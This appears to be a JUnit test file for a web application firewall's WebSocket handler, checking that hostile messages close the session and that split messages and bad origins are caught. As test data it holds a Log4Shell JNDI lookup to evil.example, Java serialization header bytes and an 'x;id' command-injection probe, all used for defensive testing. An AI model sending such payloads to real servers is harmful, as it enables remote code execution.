package com.aiwaf.spring;

import com.aiwaf.core.AiwafConfig;
import org.junit.jupiter.api.Test;
import org.springframework.web.socket.BinaryMessage;
import org.springframework.web.socket.CloseStatus;
import org.springframework.web.socket.TextMessage;
import org.springframework.web.socket.WebSocketMessage;
import org.springframework.web.socket.WebSocketSession;
import org.springframework.web.socket.handler.TextWebSocketHandler;

import java.lang.reflect.Proxy;
import java.net.URI;
import java.util.ArrayList;
import java.util.List;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertNull;

class AiwafWebSocketHandlerTest {
    /** A session that records what it was closed with. */
    private static WebSocketSession session(CloseStatus[] closed) {
        return (WebSocketSession) Proxy.newProxyInstance(WebSocketSession.class.getClassLoader(), new Class<?>[] {WebSocketSession.class},
                (proxy, method, args) -> switch (method.getName()) {
                    case "getUri" -> URI.create("ws://localhost/chat?room=1");
                    case "close" -> {
                        closed[0] = args == null ? CloseStatus.NORMAL : (CloseStatus) args[0];
                        yield null;
                    }
                    case "isOpen" -> closed[0] == null;
                    case "getId" -> "s1";
                    default -> null;
                });
    }

    @Test
    void messagesReachTheHandlerUntilOneHasAFinding() throws Exception {
        List<Object> seen = new ArrayList<>();
        TextWebSocketHandler delegate = new TextWebSocketHandler() {
            @Override
            public void handleMessage(WebSocketSession session, WebSocketMessage<?> message) {
                seen.add(message.getPayload());
            }
        };
        AiwafConfig config = new AiwafConfig();
        AiwafWebSocketHandler handler = new AiwafWebSocketHandler(delegate, config);
        CloseStatus[] closed = {null};
        WebSocketSession session = session(closed);
        handler.handleMessage(session, new TextMessage("hello there"));
        assertNull(closed[0]);
        handler.handleMessage(session, new TextMessage("{\"q\": \"${jndi:ldap://evil.example/a}\"}"));
        assertEquals(1008, closed[0].getCode());
        assertEquals(List.of("hello there"), seen);
        closed[0] = null;
        handler.handleMessage(session, new BinaryMessage(new byte[] {(byte) 0xac, (byte) 0xed, 0, 5, 's', 'r'}));
        assertEquals(1008, closed[0].getCode());
        config.requestBodyInspectionBytes = 8;
        closed[0] = null;
        handler.handleMessage(session, new TextMessage("a".repeat(100)));
        assertEquals(1009, closed[0].getCode());
        config.sqlInjectionMode = "monitor";
        closed[0] = null;
        handler.handleMessage(session, new TextMessage("x;id"));
        assertNull(closed[0]);
        assertEquals("x;id", seen.get(seen.size() - 1));
    }

    @Test
    void partsAreCheckedAsOneWholeMessage() throws Exception {
        List<Object> seen = new ArrayList<>();
        TextWebSocketHandler delegate = new TextWebSocketHandler() {
            @Override
            public void handleMessage(WebSocketSession session, WebSocketMessage<?> message) {
                seen.add(message.getPayload() + (message.isLast() ? "" : "..."));
            }
        };
        AiwafConfig config = new AiwafConfig();
        AiwafWebSocketHandler handler = new AiwafWebSocketHandler(delegate, config);
        // The container is asked for whole messages.
        assertEquals(false, handler.supportsPartialMessages());
        CloseStatus[] closed = {null};
        WebSocketSession session = session(closed);
        // An attack split across parts: neither part alone has a finding.
        handler.handleMessage(session, new TextMessage("{\"q\": \"${jn", false));
        handler.handleMessage(session, new TextMessage("di:ldap://evil.example/a}\"}", true));
        assertEquals(1008, closed[0].getCode());
        assertEquals(List.of(), seen);
        // Clean parts reach the handler as one whole message; binary too.
        closed[0] = null;
        handler.handleMessage(session, new TextMessage("hello ", false));
        handler.handleMessage(session, new TextMessage("there", true));
        handler.handleMessage(session, new BinaryMessage(new byte[] {1, 2}, false));
        handler.handleMessage(session, new BinaryMessage(new byte[] {3}, true));
        assertNull(closed[0]);
        assertEquals(2, seen.size());
        assertEquals("hello there", seen.get(0));
        // Past the size limit: 1009 in block mode.
        config.requestBodyInspectionBytes = 8;
        handler.handleMessage(session, new TextMessage("aaaaaa", false));
        handler.handleMessage(session, new TextMessage("aaaaaa", false));
        assertEquals(1009, closed[0].getCode());
        // In monitor mode it's logged, and the message goes on in its parts.
        config.sqlInjectionMode = "monitor";
        closed[0] = null;
        seen.clear();
        handler.handleMessage(session, new TextMessage("aaaaaa", false));
        handler.handleMessage(session, new TextMessage("bbbbbb", false));
        handler.handleMessage(session, new TextMessage("cc", true));
        assertNull(closed[0]);
        assertEquals(List.of("aaaaaabbbbbb...", "cc"), seen);
        handler.handleMessage(session, new TextMessage("xxxxxx", false));
        handler.handleMessage(session, new TextMessage("yyyyyy", true));
        assertEquals("xxxxxxyyyyyy", seen.get(2));
        // Off: parts pass as they come.
        config.sqlInjectionMode = "off";
        seen.clear();
        handler.handleMessage(session, new TextMessage("p", false));
        assertEquals(List.of("p..."), seen);
        handler.afterConnectionClosed(session, CloseStatus.NORMAL);
    }

    @Test
    void aRefusedSessionNeverReachesTheHandler() throws Exception {
        List<String> events = new ArrayList<>();
        TextWebSocketHandler delegate = new TextWebSocketHandler() {
            @Override
            public void afterConnectionEstablished(WebSocketSession session) {
                events.add("open");
            }

            @Override
            public void handleMessage(WebSocketSession session, WebSocketMessage<?> message) {
                events.add("message");
            }

            @Override
            public void afterConnectionClosed(WebSocketSession session, CloseStatus status) {
                events.add("close");
            }
        };
        AiwafConfig config = new AiwafConfig();
        config.websocketAllowedOrigins = List.of("https://app.example.com");
        org.springframework.http.HttpHeaders headers = new org.springframework.http.HttpHeaders();
        headers.setOrigin("https://evil.example.net");
        CloseStatus[] closed = {null};
        WebSocketSession session = (WebSocketSession) Proxy.newProxyInstance(WebSocketSession.class.getClassLoader(),
                new Class<?>[] {WebSocketSession.class}, (proxy, method, args) -> switch (method.getName()) {
                    case "getUri" -> URI.create("ws://localhost/chat");
                    case "getHandshakeHeaders" -> headers;
                    case "close" -> {
                        closed[0] = (CloseStatus) args[0];
                        yield null;
                    }
                    case "getId" -> "s1";
                    default -> null;
                });
        AiwafWebSocketHandler handler = new AiwafWebSocketHandler(delegate, config);
        handler.afterConnectionEstablished(session);
        assertEquals(1008, closed[0].getCode());
        handler.handleMessage(session, new TextMessage("hello"));
        handler.afterConnectionClosed(session, closed[0]);
        assertEquals(List.of(), events);
        // Monitor mode logs the refusal and lets the session in.
        config.sqlInjectionMode = "monitor";
        closed[0] = null;
        handler.afterConnectionEstablished(session);
        handler.handleMessage(session, new TextMessage("hello"));
        handler.afterConnectionClosed(session, CloseStatus.NORMAL);
        assertNull(closed[0]);
        assertEquals(List.of("open", "message", "close"), events);
        // A failing authorize hook lets no one in.
        config.sqlInjectionMode = "block";
        config.websocketAllowedOrigins = List.of();
        AiwafWebSocketHandler failing = new AiwafWebSocketHandler(delegate, config, s -> {
            throw new IllegalStateException("down");
        });
        failing.afterConnectionEstablished(session);
        assertEquals(1008, closed[0].getCode());
    }
}
